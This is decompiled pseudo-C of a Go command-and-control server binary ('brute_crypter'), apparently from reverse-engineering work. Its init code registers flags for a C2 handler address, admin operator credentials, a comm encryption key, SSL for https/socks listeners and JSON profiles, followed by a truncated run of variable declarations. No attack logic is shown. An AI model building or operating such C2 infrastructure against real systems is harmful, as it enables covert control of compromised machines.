
/* ---- main.init  @ ./brute_crypter.go:13  ---- */
// main.init
__int64 __golang main.init(__int64 a1)
{
  __int64 v1; // r14
  flag.FlagSet *v2; // rdx
  void **v3; // r11
  __int64 v4; // rax
  void **v5; // r11
  __int64 v6; // rax
  void **v7; // r11
  __int64 v8; // rax
  void **v9; // r11
  __int64 v10; // rax
  void **v11; // r11
  __int64 v12; // rax
  void **v13; // r11
  __int64 v14; // rax
  void **v15; // r11
  __int64 v16; // rax
  void **v17; // r11
  __int64 v18; // rax
  void **v19; // r11
  __int64 v20; // rax
  void **v21; // r11
  __int64 v22; // rax
  void **v23; // r11
  __int64 v24; // rax
  void *v25; // rdx
  __int64 v26; // rax
  void *v27; // rdx
  void **v28; // rax
  __int64 v29; // rcx
  __int64 v30; // rdx
  void **v31; // r11
  __int64 v32; // rax
  __int64 v33; // rax
  __int64 v34; // rax
  __int64 v35; // rax
  void **v36; // r11
  __int64 v37; // rax
  void **v38; // r11
  __int64 v39; // rax
  void **v40; // r11
  __int64 v41; // rax
  void **v42; // r11
  __int64 v43; // rax
  __int64 v45; // [rsp+8h] [rbp-18h]
  __int64 v46; // [rsp+10h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+20h] [rbp+0h] BYREF
  flag.FlagSet *p_flag.FlagSet; // 0:^38.8
  `struct { F uintptr; R *flag.FlagSet }` *`p_struct { F uintptr; R *flag.FlagSet }`; // 0:rax.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  main.map.init.0();
  p_flag.FlagSet = (flag.FlagSet *)runtime.newobject(&RTYPE_flag.FlagSet);
  p_flag.FlagSet->name.str = nullptr;
  p_flag.FlagSet->errorHandling = 0;
  `p_struct { F uintptr; R *flag.FlagSet }` = (`struct { F uintptr; R *flag.FlagSet }` *)runtime.newobject(&`RTYPE_struct { F uintptr; R *flag.FlagSet }`);
  `p_struct { F uintptr; R *flag.FlagSet }`->F = (uintptr)`flag.(*FlagSet).defaultUsage-fm`;
  if ( dword_B89DB0 != 0 )
  {
    v3 = runtime.gcWriteBarrier4();
    v2 = p_flag.FlagSet;
    *v3 = p_flag.FlagSet;
    v3[1] = `p_struct { F uintptr; R *flag.FlagSet }`;
    v3[2] = p_flag.FlagSet->Usage;
    v3[3] = qword_B59020;
  }
  else
  {
    v2 = p_flag.FlagSet;
  }
  `p_struct { F uintptr; R *flag.FlagSet }`->R = v2;
  v2->Usage = (PTR_func())`p_struct { F uintptr; R *flag.FlagSet }`;
  qword_B59020 = v2;
  v4 = `flag.(*FlagSet).String`(v2, L"h", 1, 0, 0, "C2 handler IP address. eg.: 127.0.0.1:8080", 42);
  if ( dword_B89DB0 != 0 )
  {
    v5 = runtime.gcWriteBarrier2();
    *v5 = (void *)v4;
    v5[1] = (void *)qword_B59028;
  }
  qword_B59028 = v4;
  v6 = `flag.(*FlagSet).String`(qword_B59020, &unk_910AA0, 1, 0, 0, "C2 admin operator", 17);
  if ( dword_B89DB0 != 0 )
  {
    v7 = runtime.gcWriteBarrier2();
    *v7 = (void *)v6;
    v7[1] = (void *)qword_B59030;
  }
  qword_B59030 = v6;
  v8 = `flag.(*FlagSet).String`(qword_B59020, &unk_84BFBC, 1, 0, 0, "C2 admin pass", 13);
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    *v9 = (void *)v8;
    v9[1] = (void *)qword_B59038;
  }
  qword_B59038 = v8;
  v10 = `flag.(*FlagSet).String`(qword_B59020, &unk_90F068, 1, 0, 0, "Comm encryption key", 19);
  if ( dword_B89DB0 != 0 )
  {
    v11 = runtime.gcWriteBarrier2();
    *v11 = (void *)v10;
    v11[1] = (void *)qword_B59040;
  }
  qword_B59040 = v10;
  v12 = `flag.(*FlagSet).String`(
          qword_B59020,
          &unk_84C03B,
          2,
          0,
          0,
          "SSL certificate file for https/socks listener",
          45);
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    *v13 = (void *)v12;
    v13[1] = (void *)qword_B59048;
  }
  qword_B59048 = v12;
  v14 = `flag.(*FlagSet).String`(qword_B59020, &unk_84C03D, 2, 0, 0, "SSL key file for https/socks listener", 37);
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    *v15 = (void *)v14;
    v15[1] = (void *)qword_B59050;
  }
  qword_B59050 = v14;
  v16 = `flag.(*FlagSet).String`(
          qword_B59020,
          &unk_910AA8,
          1,
          0,
          0,
          "Reads a json C4 profile to start a server (this is a standalone parameter)",
          74);
  if ( dword_B89DB0 != 0 )
  {
    v17 = runtime.gcWriteBarrier2();
    *v17 = (void *)v16;
    v17[1] = (void *)qword_B59058;
  }
  qword_B59058 = v16;
  v18 = `flag.(*FlagSet).Bool`(
          qword_B59020,
          &unk_84C03F,
          2,
          0,
          "Generates a sample c4 profile configuration (this is a standalone parameter)",
          76);
  if ( dword_B89DB0 != 0 )
  {
    v19 = runtime.gcWriteBarrier2();
    *v19 = (void *)v18;
    v19[1] = (void *)qword_B59060;
  }
  qword_B59060 = v18;
  v20 = `flag.(*FlagSet).String`(
          qword_B59020,
          &unk_910AC0,
          1,
          0,
          0,
          "Restores server configuration from a operator provided autosaved profile",
          72);
  if ( dword_B89DB0 != 0 )
  {
    v21 = runtime.gcWriteBarrier2();
    *v21 = (void *)v20;
    v21[1] = (void *)qword_B59068;
  }
  qword_B59068 = v20;
  v22 = `flag.(*FlagSet).Bool`(qword_B59020, &unk_90F070, 1, 0, "Force overwrite existing autosaved profile", 42);
  if ( dword_B89DB0 != 0 )
  {
    v23 = runtime.gcWriteBarrier2();
    *v23 = (void *)v22;
    v23[1] = (void *)qword_B59070;
  }
  qword_B59070 = v22;
  v46 = runtime.makemap_small(v22);
  v45 = runtime.makemap_small(v46);
  v24 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v45, &unk_84C11D, 3);
  *(_OWORD *)(v24 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v25 = *(void **)v24;
    *runtime.gcWriteBarrier1() = v25;
  }
  *(_QWORD *)v24 = &unk_B89820;
  v26 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v45, &unk_84C120, 3);
  *(_OWORD *)(v26 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v27 = *(void **)v26;
    *runtime.gcWriteBarrier1() = v27;
  }
  *(_QWORD *)v26 = &unk_B89820;
  v28 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v46, "sharpreflect", 12);
  if ( dword_B89DB0 != 0 )
  {
    v31 = runtime.gcWriteBarrier4();
    v29 = v45;
    *v31 = (void *)v45;
    v31[1] = *v28;
    v30 = v46;
    v31[2] = (void *)v46;
    v31[3] = (void *)qword_B59140;
  }
  else
  {
    v29 = v45;
    v30 = v46;
  }
  *v28 = (void *)v29;
  qword_B59140 = v30;
  v32 = main.map.init.1();
  v33 = main.map.init.2(v32);
  v34 = main.map.init.3(v33);
  v35 = runtime.makemap_small(v34);
  if ( dword_B89DB0 != 0 )
  {
    v36 = runtime.gcWriteBarrier2();
    *v36 = (void *)v35;
    v36[1] = (void *)qword_B59160;
  }
  qword_B59160 = v35;
  v37 = runtime.makemap_small(v35);
  if ( dword_B89DB0 != 0 )
  {
    v38 = runtime.gcWriteBarrier2();
    *v38 = (void *)v37;
    v38[1] = (void *)qword_B59168;
  }
  qword_B59168 = v37;
  v39 = runtime.makemap_small(v37);
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    *v40 = (void *)v39;
    v40[1] = (void *)qword_B59170;
  }
  qword_B59170 = v39;
  v41 = runtime.makemap_small(v39);
  if ( dword_B89DB0 != 0 )
  {
    v42 = runtime.gcWriteBarrier2();
    *v42 = (void *)v41;
    v42[1] = (void *)qword_B59178;
  }
  qword_B59178 = v41;
  v43 = main.map.init.4();
  return main.map.init.5(v43);
}


/* ---- main.map.init.0  @ ./brute_crypter.go:13  ---- */
// main.map.init.0
`interface {}` **__golang main.map.init.0(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  `interface {}` *v3; // rsi
  void **v4; // r11
  `interface {}` **v5; // rax
  `interface {}` *v6; // rcx
  void **v7; // r11
  __int64 v8; // rax
  `interface {}` *v9; // rdx
  void **v10; // r11
  `interface {}` **v11; // rax
  `interface {}` *v12; // rcx
  void **v13; // r11
  __int64 v14; // rax
  `interface {}` *v15; // rdx
  void **v16; // r11
  `interface {}` **v17; // rax
  `interface {}` *v18; // rcx
  void **v19; // r11
  __int64 v20; // rax
  `interface {}` *v21; // rdx
  void **v22; // r11
  `interface {}` **v23; // rax
  `interface {}` *v24; // rcx
  void **v25; // r11
  __int64 v26; // rax
  `interface {}` *v27; // rdx
  void **v28; // r11
  `interface {}` **v29; // rax
  `interface {}` *v30; // rcx
  void **v31; // r11
  __int64 v32; // rax
  `interface {}` *v33; // rdx
  void **v34; // r11
  `interface {}` **v35; // rax
  `interface {}` *v36; // rcx
  void **v37; // r11
  __int64 v38; // rax
  `interface {}` *v39; // rdx
  void **v40; // r11
  `interface {}` **v41; // rax
  `interface {}` *v42; // rcx
  void **v43; // r11
  __int64 v44; // rax
  `interface {}` *v45; // rdx
  void **v46; // r11
  `interface {}` **v47; // rax
  `interface {}` *v48; // rcx
  void **v49; // r11
  __int64 v50; // rax
  `interface {}` *v51; // rdx
  void **v52; // r11
  `interface {}` **v53; // rax
  `interface {}` *v54; // rcx
  void **v55; // r11
  __int64 v56; // rax
  `interface {}` *v57; // rdx
  void **v58; // r11
  `interface {}` **v59; // rax
  `interface {}` *v60; // rcx
  void **v61; // r11
  __int64 v62; // rax
  `interface {}` *v63; // rdx
  void **v64; // r11
  `interface {}` **v65; // rax
  `interface {}` *v66; // rcx
  void **v67; // r11
  __int64 v68; // rax
  `interface {}` *v69; // rdx
  void **v70; // r11
  `interface {}` **v71; // rax
  `interface {}` *v72; // rcx
  void **v73; // r11
  __int64 v74; // rax
  `interface {}` *v75; // rdx
  void **v76; // r11
  `interface {}` **v77; // rax
  `interface {}` *v78; // rcx
  void **v79; // r11
  __int64 v80; // rax
  `interface {}` *v81; // rdx
  void **v82; // r11
  `interface {}` **v83; // rax
  `interface {}` *v84; // rcx
  void **v85; // r11
  __int64 v86; // rax
  `interface {}` *v87; // rdx
  void **v88; // r11
  `interface {}` **v89; // rax
  `interface {}` *v90; // rcx
  void **v91; // r11
  __int64 v92; // rax
  `interface {}` *v93; // rdx
  void **v94; // r11
  __int64 v95; // rax
  `interface {}` *v96; // rdx
  void **v97; // r11
  `interface {}` **v98; // rax
  `interface {}` *v99; // rcx
  void **v100; // r11
  __int64 v101; // rax
  `interface {}` *v102; // rdx
  void **v103; // r11
  __int64 v104; // rax
  `interface {}` *v105; // rdx
  void **v106; // r11
  `interface {}` **v107; // rax
  `interface {}` *v108; // rcx
  void **v109; // r11
  __int64 v110; // rax
  `interface {}` *v111; // rdx
  void **v112; // r11
  __int64 v113; // rax
  `interface {}` *v114; // rdx
  void **v115; // r11
  `interface {}` **v116; // rax
  `interface {}` *v117; // rcx
  void **v118; // r11
  __int64 v119; // rax
  `interface {}` *v120; // rdx
  void **v121; // r11
  `interface {}` **v122; // rax
  `interface {}` *v123; // rcx
  void **v124; // r11
  __int64 v125; // rax
  `interface {}` *v126; // rdx
  void **v127; // r11
  `interface {}` **v128; // rax
  `interface {}` *v129; // rcx
  void **v130; // r11
  __int64 v131; // rax
  `interface {}` *v132; // rdx
  void **v133; // r11
  `interface {}` **v134; // rax
  `interface {}` *v135; // rcx
  void **v136; // r11
  __int64 v137; // rax
  `interface {}` *v138; // rdx
  void **v139; // r11
  `interface {}` **v140; // rax
  `interface {}` *v141; // rcx
  void **v142; // r11
  __int64 v143; // rax
  `interface {}` *v144; // rdx
  void **v145; // r11
  `interface {}` **v146; // rax
  `interface {}` *v147; // rcx
  void **v148; // r11
  __int64 v149; // rax
  `interface {}` *v150; // rdx
  void **v151; // r11
  `interface {}` **v152; // rax
  `interface {}` *v153; // rcx
  void **v154; // r11
  __int64 v155; // rax
  `interface {}` *v156; // rdx
  void **v157; // r11
  `interface {}` **v158; // rax
  `interface {}` *v159; // rcx
  void **v160; // r11
  __int64 v161; // rax
  `interface {}` *v162; // rdx
  void **v163; // r11
  `interface {}` **v164; // rax
  `interface {}` *v165; // rcx
  void **v166; // r11
  __int64 v167; // rax
  `interface {}` *v168; // rdx
  void **v169; // r11
  `interface {}` **v170; // rax
  `interface {}` *v171; // rcx
  void **v172; // r11
  __int64 v173; // rax
  `interface {}` *v174; // rdx
  void **v175; // r11
  __int64 v176; // rax
  `interface {}` *v177; // rdx
  void **v178; // r11
  `interface {}` **v179; // rax
  `interface {}` *v180; // rcx
  void **v181; // r11
  __int64 v182; // rax
  `interface {}` *v183; // rdx
  void **v184; // r11
  `interface {}` **v185; // rax
  `interface {}` *v186; // rcx
  void **v187; // r11
  __int64 v188; // rax
  `interface {}` *v189; // rdx
  void **v190; // r11
  `interface {}` **v191; // rax
  `interface {}` *v192; // rcx
  void **v193; // r11
  __int64 v194; // rax
  `interface {}` *v195; // rdx
  void **v196; // r11
  `interface {}` **v197; // rax
  `interface {}` *v198; // rcx
  void **v199; // r11
  __int64 v200; // rax
  `interface {}` *v201; // rdx
  void **v202; // r11
  `interface {}` **v203; // rax
  `interface {}` *v204; // rcx
  void **v205; // r11
  __int64 v206; // rax
  `interface {}` *v207; // rdx
  void **v208; // r11
  __int64 v209; // rax
  `interface {}` *v210; // rdx
  void **v211; // r11
  `interface {}` **v212; // rax
  `interface {}` *v213; // rcx
  void **v214; // r11
  __int64 v215; // rax
  `interface {}` *v216; // rdx
  void **v217; // r11
  `interface {}` **v218; // rax
  `interface {}` *v219; // rcx
  void **v220; // r11
  __int64 v221; // rax
  `interface {}` *v222; // rdx
  void **v223; // r11
  __int64 v224; // rax
  `interface {}` *v225; // rdx
  void **v226; // r11
  `interface {}` **v227; // rax
  `interface {}` *v228; // rcx
  void **v229; // r11
  __int64 v230; // rax
  `interface {}` *v231; // rdx
  void **v232; // r11
  `interface {}` **v233; // rax
  `interface {}` *v234; // rcx
  void **v235; // r11
  __int64 v236; // rax
  `interface {}` *v237; // rdx
  void **v238; // r11
  `interface {}` **v239; // rax
  `interface {}` *v240; // rcx
  void **v241; // r11
  __int64 v242; // rax
  `interface {}` *v243; // rdx
  void **v244; // r11
  `interface {}` **v245; // rax
  `interface {}` *v246; // rcx
  void **v247; // r11
  __int64 v248; // rax
  `interface {}` *v249; // rdx
  void **v250; // r11
  `interface {}` **v251; // rax
  `interface {}` *v252; // rcx
  void **v253; // r11
  __int64 v254; // rax
  `interface {}` *v255; // rdx
  void **v256; // r11
  __int64 v257; // rax
  `interface {}` *v258; // rdx
  void **v259; // r11
  `interface {}` **v260; // rax
  `interface {}` *v261; // rcx
  void **v262; // r11
  __int64 v263; // rax
  `interface {}` *v264; // rdx
  void **v265; // r11
  `interface {}` **v266; // rax
  `interface {}` *v267; // rcx
  void **v268; // r11
  __int64 v269; // rax
  `interface {}` *v270; // rdx
  void **v271; // r11
  __int64 v272; // rax
  `interface {}` *v273; // rdx
  void **v274; // r11
  `interface {}` **v275; // rax
  `interface {}` *v276; // rcx
  void **v277; // r11
  __int64 v278; // rax
  `interface {}` *v279; // rdx
  void **v280; // r11
  __int64 v281; // rax
  `interface {}` *v282; // rdx
  void **v283; // r11
  `interface {}` **v284; // rax
  `interface {}` *v285; // rcx
  void **v286; // r11
  __int64 v287; // rax
  `interface {}` *v288; // rdx
  void **v289; // r11
  __int64 v290; // rax
  `interface {}` *v291; // rdx
  void **v292; // r11
  `interface {}` **v293; // rax
  `interface {}` *v294; // rcx
  void **v295; // r11
  __int64 v296; // rax
  `interface {}` *v297; // rdx
  void **v298; // r11
  `interface {}` **v299; // rax
  `interface {}` *v300; // rcx
  void **v301; // r11
  __int64 v302; // rax
  `interface {}` *v303; // rdx
  void **v304; // r11
  __int64 v305; // rax
  `interface {}` *v306; // rdx
  void **v307; // r11
  `interface {}` **v308; // rax
  `interface {}` *v309; // rcx
  void **v310; // r11
  __int64 v311; // rax
  `interface {}` *v312; // rdx
  void **v313; // r11
  `interface {}` **v314; // rax
  `interface {}` *v315; // rcx
  void **v316; // r11
  __int64 v317; // rax
  `interface {}` *v318; // rdx
  void **v319; // r11
  __int64 v320; // rax
  `interface {}` *v321; // rdx
  void **v322; // r11
  `interface {}` **v323; // rax
  `interface {}` *v324; // rcx
  void **v325; // r11
  __int64 v326; // rax
  `interface {}` *v327; // rdx
  void **v328; // r11
  __int64 v329; // rax
  `interface {}` *v330; // rdx
  void **v331; // r11
  `interface {}` **v332; // rax
  `interface {}` *v333; // rcx
  void **v334; // r11
  __int64 v335; // rax
  `interface {}` *v336; // rdx
  void **v337; // r11
  __int64 v338; // rax
  `interface {}` *v339; // rdx
  void **v340; // r11
  `interface {}` **v341; // rax
  `interface {}` *v342; // rcx
  void **v343; // r11
  __int64 v344; // rax
  `interface {}` *v345; // rdx
  void **v346; // r11
  `interface {}` **v347; // rax
  `interface {}` *v348; // rcx
  void **v349; // r11
  __int64 v350; // rax
  `interface {}` *v351; // rdx
  void **v352; // r11
  `interface {}` **v353; // rax
  `interface {}` *v354; // rcx
  void **v355; // r11
  __int64 v356; // rax
  `interface {}` *v357; // rdx
  void **v358; // r11
  `interface {}` **v359; // rax
  `interface {}` *v360; // rcx
  void **v361; // r11
  __int64 v362; // rax
  `interface {}` *v363; // rdx
  void **v364; // r11
  `interface {}` **v365; // rax
  `interface {}` *v366; // rcx
  void **v367; // r11
  __int64 v368; // rax
  `interface {}` *v369; // rdx
  void **v370; // r11
  `interface {}` **v371; // rax
  `interface {}` *v372; // rcx
  void **v373; // r11
  __int64 v374; // rax
  `interface {}` *v375; // rdx
  void **v376; // r11
  `interface {}` **v377; // rax
  `interface {}` *v378; // rcx
  void **v379; // r11
  __int64 v380; // rax
  `interface {}` *v381; // rdx
  void **v382; // r11
  `interface {}` **v383; // rax
  `interface {}` *v384; // rcx
  void **v385; // r11
  __int64 v386; // rax
  `interface {}` *v387; // rdx
  void **v388; // r11
  `interface {}` **v389; // rax
  `interface {}` *v390; // rcx
  void **v391; // r11
  __int64 v392; // rax
  `interface {}` *v393; // rdx
  void **v394; // r11
  `interface {}` **v395; // rax
  `interface {}` *v396; // rcx
  void **v397; // r11
  __int64 v398; // rax
  `interface {}` *v399; // rdx
  void **v400; // r11
  `interface {}` **v401; // rax
  `interface {}` *v402; // rcx
  void **v403; // r11
  __int64 v404; // rax
  `interface {}` *v405; // rdx
  void **v406; // r11
  `interface {}` **v407; // rax
  `interface {}` *v408; // rcx
  void **v409; // r11
  __int64 v410; // rax
  `interface {}` *v411; // rdx
  void **v412; // r11
  `interface {}` **v413; // rax
  `interface {}` *v414; // rcx
  void **v415; // r11
  __int64 v416; // rax
  `interface {}` *v417; // rdx
  void **v418; // r11
  `interface {}` **v419; // rax
  `interface {}` *v420; // rcx
  void **v421; // r11
  __int64 v422; // rax
  `interface {}` *v423; // rdx
  void **v424; // r11
  `interface {}` **v425; // rax
  `interface {}` *v426; // rcx
  void **v427; // r11
  __int64 v428; // rax
  `interface {}` *v429; // rdx
  void **v430; // r11
  `interface {}` **v431; // rax
  `interface {}` *v432; // rcx
  void **v433; // r11
  __int64 v434; // rax
  `interface {}` *v435; // rdx
  void **v436; // r11
  `interface {}` **v437; // rax
  `interface {}` *v438; // rcx
  void **v439; // r11
  __int64 v440; // rax
  `interface {}` *v441; // rdx
  void **v442; // r11
  `interface {}` **v443; // rax
  `interface {}` *v444; // rcx
  void **v445; // r11
  __int64 v446; // rax
  `interface {}` *v447; // rdx
  void **v448; // r11
  `interface {}` **v449; // rax
  `interface {}` *v450; // rcx
  void **v451; // r11
  __int64 v452; // rax
  `interface {}` *v453; // rdx
  void **v454; // r11
  `interface {}` **v455; // rax
  `interface {}` *v456; // rcx
  void **v457; // r11
  __int64 v458; // rax
  `interface {}` *v459; // rdx
  void **v460; // r11
  `interface {}` **v461; // rax
  `interface {}` *v462; // rcx
  void **v463; // r11
  __int64 v464; // rax
  `interface {}` *v465; // rdx
  void **v466; // r11
  `interface {}` **v467; // rax
  `interface {}` *v468; // rcx
  void **v469; // r11
  __int64 v470; // rax
  `interface {}` *v471; // rdx
  void **v472; // r11
  `interface {}` **v473; // rax
  `interface {}` *v474; // rcx
  void **v475; // r11
  __int64 v476; // rax
  `interface {}` *v477; // rdx
  void **v478; // r11
  `interface {}` **v479; // rax
  `interface {}` *v480; // rcx
  void **v481; // r11
  __int64 v482; // rax
  `interface {}` *v483; // rdx
  void **v484; // r11
  `interface {}` **v485; // rax
  `interface {}` *v486; // rcx
  void **v487; // r11
  __int64 v488; // rax
  `interface {}` *v489; // rdx
  void **v490; // r11
  `interface {}` **v491; // rax
  `interface {}` *v492; // rcx
  void **v493; // r11
  __int64 v494; // rax
  `interface {}` *v495; // rdx
  void **v496; // r11
  `interface {}` **v497; // rax
  `interface {}` *v498; // rcx
  void **v499; // r11
  __int64 v500; // rax
  `interface {}` *v501; // rdx
  void **v502; // r11
  `interface {}` **v503; // rax
  `interface {}` *v504; // rcx
  void **v505; // r11
  __int64 v506; // rax
  `interface {}` *v507; // rdx
  void **v508; // r11
  `interface {}` **v509; // rax
  `interface {}` *v510; // rcx
  void **v511; // r11
  __int64 v512; // rax
  `interface {}` *v513; // rdx
  void **v514; // r11
  __int64 v515; // rax
  `interface {}` *v516; // rdx
  void **v517; // r11
  `interface {}` **v518; // rax
  `interface {}` *v519; // rcx
  void **v520; // r11
  __int64 v521; // rax
  `interface {}` *v522; // rdx
  void **v523; // r11
  `interface {}` **v524; // rax
  `interface {}` *v525; // rcx
  void **v526; // r11
  __int64 v527; // rax
  `interface {}` *v528; // rdx
  void **v529; // r11
  `interface {}` **v530; // rax
  `interface {}` *v531; // rcx
  void **v532; // r11
  __int64 v533; // rax
  `interface {}` *v534; // rdx
  void **v535; // r11
  `interface {}` **v536; // rax
  `interface {}` *v537; // rcx
  void **v538; // r11
  __int64 v539; // rax
  `interface {}` *v540; // rdx
  void **v541; // r11
  `interface {}` **v542; // rax
  `interface {}` *v543; // rcx
  void **v544; // r11
  __int64 v545; // rax
  `interface {}` *v546; // rdx
  void **v547; // r11
  `interface {}` **v548; // rax
  `interface {}` *v549; // rcx
  void **v550; // r11
  __int64 v551; // rax
  `interface {}` *v552; // rdx
  void **v553; // r11
  `interface {}` **v554; // rax
  `interface {}` *v555; // rcx
  void **v556; // r11
  __int64 v557; // rax
  `interface {}` *v558; // rdx
  void **v559; // r11
  `interface {}` **v560; // rax
  `interface {}` *v561; // rcx
  void **v562; // r11
  __int64 v563; // rax
  `interface {}` *v564; // rdx
  void **v565; // r11
  `interface {}` **v566; // rax
  `interface {}` *v567; // rcx
  void **v568; // r11
  __int64 v569; // rax
  `interface {}` *v570; // rdx
  void **v571; // r11
  `interface {}` **v572; // rax
  `interface {}` *v573; // rcx
  void **v574; // r11
  void *v575; // rax
  void **v576; // r11
  `interface {}` **v577; // rax
  `interface {}` *v578; // rcx
  void **v579; // r11
  void *v580; // rax
  void **v581; // r11
  `interface {}` **v582; // rax
  `interface {}` *v583; // rcx
  void **v584; // r11
  void *v585; // rax
  void **v586; // r11
  `interface {}` **v587; // rax
  `interface {}` *v588; // rcx
  void **v589; // r11
  void *v590; // rax
  void **v591; // r11
  `interface {}` **v592; // rax
  `interface {}` *v593; // rcx
  void **v594; // r11
  void *v595; // rax
  void **v596; // r11
  `interface {}` **v597; // rax
  `interface {}` *v598; // rcx
  void **v599; // r11
  void *v600; // rax
  void **v601; // r11
  `interface {}` **v602; // rax
  `interface {}` *v603; // rcx
  void **v604; // r11
  void *v605; // rax
  void **v606; // r11
  `interface {}` **v607; // rax
  `interface {}` *v608; // rcx
  void **v609; // r11
  void *v610; // rax
  void **v611; // r11
  void *v612; // rax
  void **v613; // r11
  void *v614; // rax
  void **v615; // r11
  `interface {}` **v616; // rax
  `interface {}` *v617; // rcx
  void **v618; // r11
  void *v619; // rax
  void **v620; // r11
  `interface {}` **v621; // rax
  `interface {}` *v622; // rcx
  void **v623; // r11
  void *v624; // rax
  void **v625; // r11
  void *v626; // rax
  void **v627; // r11
  `interface {}` **v628; // rax
  `interface {}` *v629; // rcx
  void **v630; // r11
  void *v631; // rax
  void **v632; // r11
  `interface {}` **v633; // rax
  `interface {}` *v634; // rcx
  void **v635; // r11
  void *v636; // rax
  void **v637; // r11
  `interface {}` **result; // rax
  `interface {}` *v639; // rcx
  __int64 v640; // rdx
  void **v641; // r11
  `[1]interface {}` *v642; // [rsp+60h] [rbp-1540h] BYREF
  `[1]interface {}` *v643; // [rsp+68h] [rbp-1538h]
  `[1]interface {}` *v644; // [rsp+70h] [rbp-1530h]
  `[1]interface {}` *v645; // [rsp+78h] [rbp-1528h]
  `[1]interface {}` *v646; // [rsp+80h] [rbp-1520h]
  `[1]interface {}` *v647; // [rsp+88h] [rbp-1518h]
  `[1]interface {}` *v648; // [rsp+90h] [rbp-1510h]
  `[1]interface {}` *v649; // [rsp+98h] [rbp-1508h]
  `[1]interface {}` *v650; // [rsp+A0h] [rbp-1500h]
  `[2]interface {}` *v651; // [rsp+A8h] [rbp-14F8h]
  `[1]interface {}` *v652; // [rsp+B0h] [rbp-14F0h]
  `[1]interface {}` *v653; // [rsp+B8h] [rbp-14E8h]
  `[1]interface {}` *v654; // [rsp+C0h] [rbp-14E0h]
  `[1]interface {}` *v655; // [rsp+C8h] [rbp-14D8h]
  `[1]interface {}` *v656; // [rsp+D0h] [rbp-14D0h]
  `[1]interface {}` *v657; // [rsp+D8h] [rbp-14C8h]
  `[1]interface {}` *v658; // [rsp+E0h] [rbp-14C0h]
  `[1]interface {}` *v659; // [rsp+E8h] [rbp-14B8h]
  `[1]interface {}` *v660; // [rsp+F0h] [rbp-14B0h]
  `[1]interface {}` *v661; // [rsp+F8h] [rbp-14A8h]
  `[1]interface {}` *v662; // [rsp+100h] [rbp-14A0h]
  `[1]interface {}` *v663; // [rsp+108h] [rbp-1498h]
  `[1]interface {}` *v664; // [rsp+110h] [rbp-1490h]
  `[1]interface {}` *v665; // [rsp+118h] [rbp-1488h]
  `[1]interface {}` *v666; // [rsp+120h] [rbp-1480h]
  `[1]interface {}` *v667; // [rsp+128h] [rbp-1478h]
  `[1]interface {}` *v668; // [rsp+130h] [rbp-1470h]
  `[1]interface {}` *v669; // [rsp+138h] [rbp-1468h]
  `[1]interface {}` *v670; // [rsp+140h] [rbp-1460h]
  `[1]interface {}` *v671; // [rsp+148h] [rbp-1458h]
  `[1]interface {}` *v672; // [rsp+150h] [rbp-1450h]
  `[1]interface {}` *v673; // [rsp+158h] [rbp-1448h]
  `[1]interface {}` *v674; // [rsp+160h] [rbp-1440h]
  `[1]interface {}` *v675; // [rsp+168h] [rbp-1438h]
  `[1]interface {}` *v676; // [rsp+170h] [rbp-1430h]
  `[1]interface {}` *v677; // [rsp+178h] [rbp-1428h]
  `[1]interface {}` *v678; // [rsp+180h] [rbp-1420h]
  `[1]interface {}` *v679; // [rsp+188h] [rbp-1418h]
  `[2]interface {}` *v680; // [rsp+190h] [rbp-1410h]
  `[2]interface {}` *v681; // [rsp+198h] [rbp-1408h]
  `[2]interface {}` *v682; // [rsp+1A0h] [rbp-1400h]
  `[1]interface {}` *v683; // [rsp+1A8h] [rbp-13F8h]
  `[2]interface {}` *v684; // [rsp+1B0h] [rbp-13F0h]
  `[1]interface {}` *v685; // [rsp+1B8h] [rbp-13E8h]
  `[2]interface {}` *v686; // [rsp+1C0h] [rbp-13E0h]
  `[2]interface {}` *v687; // [rsp+1C8h] [rbp-13D8h]
  `[2]interface {}` *v688; // [rsp+1D0h] [rbp-13D0h]
  `[1]interface {}` *v689; // [rsp+1D8h] [rbp-13C8h]
  `[2]interface {}` *v690; // [rsp+1E0h] [rbp-13C0h]
  `[1]interface {}` *v691; // [rsp+1E8h] [rbp-13B8h]
  `[1]interface {}` *v692; // [rsp+1F0h] [rbp-13B0h]
  `[1]interface {}` *v693; // [rsp+1F8h] [rbp-13A8h]
  `[1]interface {}` *v694; // [rsp+200h] [rbp-13A0h]
  `[2]interface {}` *v695; // [rsp+208h] [rbp-1398h]
  `[1]interface {}` *v696; // [rsp+210h] [rbp-1390h]
  `[2]interface {}` *v697; // [rsp+218h] [rbp-1388h]
  `[1]interface {}` *v698; // [rsp+220h] [rbp-1380h]
  `[1]interface {}` *v699; // [rsp+228h] [rbp-1378h]
  `[1]interface {}` *v700; // [rsp+230h] [rbp-1370h]
  `[1]interface {}` *v701; // [rsp+238h] [rbp-1368h]
  `[2]interface {}` *v702; // [rsp+240h] [rbp-1360h]
  `[1]interface {}` *v703; // [rsp+248h] [rbp-1358h]
  `[1]interface {}` *v704; // [rsp+250h] [rbp-1350h]
  `[1]interface {}` *v705; // [rsp+258h] [rbp-1348h]
  `[1]interface {}` *v706; // [rsp+260h] [rbp-1340h]
  `[1]interface {}` *v707; // [rsp+268h] [rbp-1338h]
  `[1]interface {}` *v708; // [rsp+270h] [rbp-1330h]
  `[1]interface {}` *v709; // [rsp+278h] [rbp-1328h]
  `[1]interface {}` *v710; // [rsp+280h] [rbp-1320h]
  `[1]interface {}` *v711; // [rsp+288h] [rbp-1318h]
  `[2]interface {}` *v712; // [rsp+290h] [rbp-1310h]
  `[2]interface {}` *v713; // [rsp+298h] [rbp-1308h]
  `[2]interface {}` *`p_[2]interface {}`; // [rsp+2A0h] [rbp-1300h]
  `[1]interface {}` *v715; // [rsp+2A8h] [rbp-12F8h]
  `[1]interface {}` *v716; // [rsp+2B0h] [rbp-12F0h]
